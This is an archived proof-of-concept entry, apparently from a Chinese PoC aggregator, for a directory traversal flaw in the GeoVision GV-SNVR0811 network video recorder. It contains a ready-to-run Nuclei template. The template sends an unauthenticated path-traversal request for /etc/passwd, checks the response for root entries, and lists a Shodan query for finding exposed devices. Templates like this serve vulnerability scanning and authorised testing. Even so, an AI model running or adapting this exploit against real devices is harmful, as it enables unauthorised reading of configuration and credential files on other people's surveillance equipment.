---
title: 'geovision-lfi: GeoVision GV-SNVR0811 - Directory Traversal'
cve: ''
severity: 高危
type: ''
vendor: ''
product: GeoVision GV-SNVR0811
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/geovision-lfi.yaml
biupoc_url: https://poc.biu.life/ti/4VtvoA04KlWDwdQ9M_gBDef1tnWsmPzx2gAVnMfWmG_oQiPwNJP9FIcAZDlW50QGGbN1jYMeP-i0vbc0I6XysTevdBdBhcVWGdtWOEM7
references:
- https://www.exploit-db.com/exploits/45065
- https://pentest-tools.com/vulnerabilities-exploits/geovision-gv-snvr0811-directory-traversal_26987
- https://s4e.io/tools/geovision-gv-snvr0811-detection-scanner
- https://www.facebook.com/SystemTek.UK/posts/geovision-gv-snvr0811-could-allow-a-remote-attacker-to-traverse-directories-on-t/10156739101749073/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.7
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-TiNsfZ2U
---

# geovision-lfi: GeoVision GV-SNVR0811 - Directory Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4VtvoA04KlWDwdQ9M_gBDef1tnWsmPzx2gAVnMfWmG_oQiPwNJP9FIcAZDlW50QGGbN1jYMeP-i0vbc0I6XysTevdBdBhcVWGdtWOEM7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GeoVision GV-SNVR0811
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The GeoVision GV-SNVR0811 network video recorder is vulnerable to a Directory Traversal vulnerability, which allows unauthenticated remote attackers to access arbitrary files on the device by manipulating the file path in HTTP requests (e.g., using ../ sequences).

## PoC

```yaml
id: geovision-lfi

info:
  name: GeoVision GV-SNVR0811 - Directory Traversal
  author: DhiyaneshDK
  severity: high
  description: |
    The GeoVision GV-SNVR0811 network video recorder is vulnerable to a Directory Traversal vulnerability, which allows unauthenticated remote attackers to access arbitrary files on the device by manipulating the file path in HTTP requests (e.g., using ../ sequences).
  impact: This could lead to unauthorized access to sensitive files, including system configurations, credentials, or other critical information.
  reference:
    - https://www.exploit-db.com/exploits/45065
  metadata:
    verified: true
    max-request: 1
    shodan-query: "Server:Cross Web Server"
  tags: geovision,lfi,cross-web,webclient,iot,vuln

http:
  - raw:
      - |
        GET /../../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "root:$")'
          - 'contains(content_type, "application/octet-stream")'
        condition: and
# digest: 4a0a00473045022100fe4d53dfc652e7f43e3ae18033b163958edf7c7850d6e73c0322ac6d7e6f6fa002201209c5ee03b0d9c385abc4fd63dec13cf3c2e56ef3d439c7d0419baa3efbc304:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_geovision-lfi-geovision-gv-snvr0811-directory-traversal.yaml`](../../pocs/2025/2025_geovision-lfi-geovision-gv-snvr0811-directory-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/geovision-lfi.yaml
- https://www.exploit-db.com/exploits/45065
- https://pentest-tools.com/vulnerabilities-exploits/geovision-gv-snvr0811-directory-traversal_26987
- https://s4e.io/tools/geovision-gv-snvr0811-detection-scanner
- https://www.facebook.com/SystemTek.UK/posts/geovision-gv-snvr0811-could-allow-a-remote-attacker-to-traverse-directories-on-t/10156739101749073/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.7
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-TiNsfZ2U
